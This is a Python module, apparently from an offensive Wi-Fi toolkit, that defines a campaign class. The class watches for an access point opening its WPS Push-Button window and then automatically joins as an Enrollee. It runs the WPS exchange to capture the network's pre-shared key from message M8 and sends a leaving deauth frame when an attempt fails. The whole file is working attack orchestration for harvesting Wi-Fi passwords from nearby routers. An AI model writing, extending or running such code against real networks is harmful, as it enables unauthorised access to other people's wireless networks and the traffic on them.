"""WpsPbcCampaign: live orchestrator for opportunistic WPS Push-Button capture.

Given an AP in (or entering) its PBC walk window, associate as an Enrollee and
run the WpsEnrollee exchange to extract the PSK from M8. This is the active piece
the Scanner/Focus arming wires to; detection itself is passive
(``AccessPoint.wps_pbc_active``).
"""

from __future__ import annotations

import asyncio
import logging
from typing import Optional

from . import treelog
from .campaign import Campaign
from wifit3.models import AccessPoint
from wifit3.wlan.array import WlanArray
from wifit3.wlan.station import (
    Association, WlanTransport, build_client_leaving,
)
from wifit3.dot11 import str_to_mac
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_ENROLLEE, wps_assoc_ie
from .wps.enrollee import WpsEnrollee
from .wps.registrar import AttemptOutcome, PinResult

logger = logging.getLogger(__name__)

SETTLE_S = 1.0  # On the AP's channel before Auth: some routers advertise PBC before they're actually ready


class WpsPbcCampaign(Campaign):
    button_id = None   # no button, auto-triggered when a PBC window opens
    key = "pbc"
    stoppable = False

    @classmethod
    def ineligible_reason(cls, ap) -> Optional[str]:
        if ap.is_hidden:
            return "hidden SSID: can't associate"
        return None

    def status_under_card(self) -> str:
        return "● WPS PBC"

    def status_headlines(self, vault) -> list[str]:
        return ["[bold green]● WPS PushButton[/bold green] window: capturing PSK"]

    def __init__(self, array: WlanArray, ap: AccessPoint, *, tx_observer=None):
        super().__init__(array, ap)
        self.bssid = ap.bssid.lower()
        self.our_mac: Optional[bytes] = None
        self.tx_observer = tx_observer
        self.outcome: Optional[AttemptOutcome] = None
        self.error: Optional[Exception] = None

    async def _loop(self) -> None:
        """One PBC enrollment attempt. The screen reads ``outcome`` once ``done``."""
        try:
            self.outcome = await self.capture()
        except Exception as exc:
            self.error = exc

    async def capture(self) -> AttemptOutcome:
        """One PBC enrollment attempt. Returns the WpsEnrollee outcome."""
        if self.stopped:
            return AttemptOutcome(PinResult.ABORTED, "<PBC>", detail="stopped before start")
        # The lease enters active monitor + own-MAC registration + ACK tally on enter, and
        # clears all three (and restores the channel) on exit.
        try:
            lease = self.array.lease(channel=self.ap.channel,
                                     bssid=str_to_mac(self.bssid), enable_rx_acks=True)
        except RuntimeError as exc:
            return AttemptOutcome(PinResult.ABORTED, "<PBC>", detail=str(exc))
        wsc_2_0 = self.ap.wps_version == "2.0"
        async with lease as iface:
            await asyncio.sleep(SETTLE_S)
            self.our_mac = lease.active_monitor_mac
            assoc = Association(iface, self.bssid, self.ap.ssid_bytes or b"",
                                self.ap, our_mac=self.our_mac,
                                assoc_trailer_ies=wps_assoc_ie(WPS_REQ_ENROLLEE, wsc_2_0),
                                should_stop=lambda: self.stopped,
                                beacon_frame=self.ap.last_beacon_frame)
            assoc.start()
            warning = iface.active_monitor_warning()
            if isinstance(warning, str):
                self.log(treelog.branch(warning))
                self.log(treelog.branch("[dim]Continuing anyway (expect failures/timeouts)[/dim]"))
            transport = WlanTransport(iface, str_to_mac(self.bssid), self.our_mac,
                                      tx_observer=self.tx_observer)
            transport.start()
            outcome = None
            try:
                if self.stopped:
                    outcome = AttemptOutcome(PinResult.ABORTED, "<PBC>", detail="stopped by user")
                else:
                    if not await assoc.associate():
                        self.log(treelog.branch(treelog.on_orange("Assoc failed")
                                                + f" [dim]({assoc.fail_reason}; running EAPOL anyway)[/dim]"))
                    outcome = await WpsEnrollee(transport, str_to_mac(self.bssid),
                                                self.our_mac, channel=self.ap.channel,
                                                wsc_2_0=wsc_2_0, log=lambda m: self.log(treelog.branch(m)),
                                                should_stop=lambda: self.stopped,
                                                msg_timeout=8.0, eapol_start_timeout=6.0,
                                                overall_timeout=40.0,
                                                tx_ack=True,
                                                ack_resends=4).run()
            finally:
                # Abandoning a (possibly mid-exchange) attempt: tell the AP we're leaving so
                # it drops our EAP session. Sent while the lease is still open (own MAC still
                # registered), so our own leaving-deauth is TA-dropped from the sink.
                if outcome is None or outcome.result is not PinResult.SUCCESS:
                    try:
                        await iface.send_no_wait(
                            build_client_leaving(str_to_mac(self.bssid), self.our_mac))
                    except Exception:
                        logger.debug("PBC leaving-deauth failed", exc_info=True)
                transport.stop()
                assoc.stop()
        return outcome
